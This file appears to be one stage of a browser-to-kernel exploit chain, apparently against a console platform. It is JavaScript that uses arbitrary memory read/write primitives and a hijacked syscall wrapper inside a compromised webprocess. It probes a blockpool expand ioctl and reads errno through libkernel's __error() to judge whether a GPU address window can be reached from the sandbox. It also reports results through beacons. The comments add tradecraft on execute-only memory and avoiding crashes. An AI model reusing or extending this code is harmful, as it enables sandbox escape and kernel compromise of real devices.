// Finding 1 — F1-A disambiguator: WHY does the blockpool expand fail? (errno capture)
//
// finding1-dmem-path.md VERDICT: F1 is LIKELY BLOCKED from the sandbox — the pool GPU-VA
// window is a container "aperture" (container+0x98) that no reserve/map ioctl can create
// (only a graphics/Gnm VA-reservation init builds apertures), and the map ioctl forces its
// VA into the 0x25.. band that never covers the pool base; switching containers needs
// priv 0x2ad the sandbox lacks. The SINGLE disambiguator is the errno of the failing
// expand (0xc020a801):
//   errno 12 (ENOMEM) -> empty window (0x805cc730 width check, 0x23 rewritten to 0xc)
//                        -> BLOCKED, as predicted.
//   errno 22 (EINVAL) -> our xp field offsets are wrong (re-check the 0x20 struct).
//   any other errno   -> the window EXISTED -> expand failed past the width check
//                        -> the map step / a GARLIC memoryType might yet populate it.
//
// errno capture: the galberik syscall wrapper does the cerror translation (returns -1 and
// stores errno). targets.errno_fn is the libkernel __error() FUNCTION (a .text address),
// NOT the errno variable — cf. userland.js:270 which CALLS it to get the errno pointer.
// (DO NOT read64(errno_fn): libkernel .text is execute-only/XOM, so an AAR read faults and
// hard-kills the webprocess with no beacon — that is exactly what the first bp_errno
// attempt did.) So we CALL __error() as the LAST call (after the failing expand, which is
// the last syscall; __error does not touch errno) to get &errno, then read64 THAT data
// pointer in poc_main.
//
// Fully safe: blockpool_open + the already-tested expand (both return -1/0, never panic) +
// a __error() call + one AAR read of its returned DATA pointer. NO write ioctl, map, mmap.
//
// Swap over payload.js. Fallbacks: bp_alloc.js, bp_query.js, dce_leak.js, payload.f12.js.

const SYS_IOCTL = 0x36;
const SYS_BLOCKPOOL_OPEN = 0x28d;
const BP_EXPAND = 0xc020a801n;
const N = 0x200000n;
const GPUVA_HI = 0x5000000000n;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const xp = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(xp + i, 0n);
  write64(xp + 0x00, N); // size
  write64(xp + 0x10, GPUVA_HI); // gpuva_hi window

  const bopen = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  const expand = poc_syscall(SYS_IOCTL, [0, BP_EXPAND, xp]); // arg0 fd patched at runtime
  // __error() — plain libkernel function call (not a syscall); returns &errno in rax.
  const errptr = { rax: 0, address: native_context.targets.errno_fn, args: [] };
  bopen.forward = [{ to: expand, arg: 0 }];

  // slots: 0 getpid, 1 bopen(fd), 2 expand(ret, LAST syscall), 3 __error()->&errno
  st = { bopen: 1, expand: 2, errptr: 3 };
  return [bopen, expand, errptr];
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}
function res64(i) {
  const lo = stage_view.getUint32(RESULT_OFF + i * 8, true) >>> 0;
  const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true) >>> 0;
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!st) {
    beacon('BPE', 'state missing');
    flush_beacons();
    return;
  }
  const bfd = res32(st.bopen);
  const er = res32(st.expand);
  const errno_ptr = res64(st.errptr); // &errno from __error()
  let errno = -1n;
  const canonical = errno_ptr !== 0n && errno_ptr !== 0xffffffffffffffffn && errno_ptr >> 48n === 0n;
  if (canonical) {
    try {
      errno = read64(errno_ptr) & 0xffffffffn;
    } catch (e) {
      beacon('BPE', `errno read threw: ${String((e && e.message) || e).slice(0, 40)}`);
    }
  } else {
    beacon('BPE', `__error() returned non-canonical ptr 0x${errno_ptr.toString(16)}`);
  }
  beacon('BPE', `bp_fd=${bfd} expand_ret=${er} errno_ptr=0x${errno_ptr.toString(16)} errno=${errno}`);

  let verdict;
  const e = Number(errno);
  if (e === 12) verdict = 'ENOMEM -> empty GPU-VA window as predicted -> F1 BLOCKED from sandbox (aperture not creatable, no priv to switch container)';
  else if (e === 22) verdict = 'EINVAL -> xp field offsets likely wrong; re-check the 0x20 expand struct before concluding';
  else verdict = `errno ${e} (NOT ENOMEM) -> window may EXIST past the width check -> map/GARLIC path could populate it; re-open the reachability question`;
  beacon('BPE', `verdict: ${verdict}`);
  flush_beacons();
}
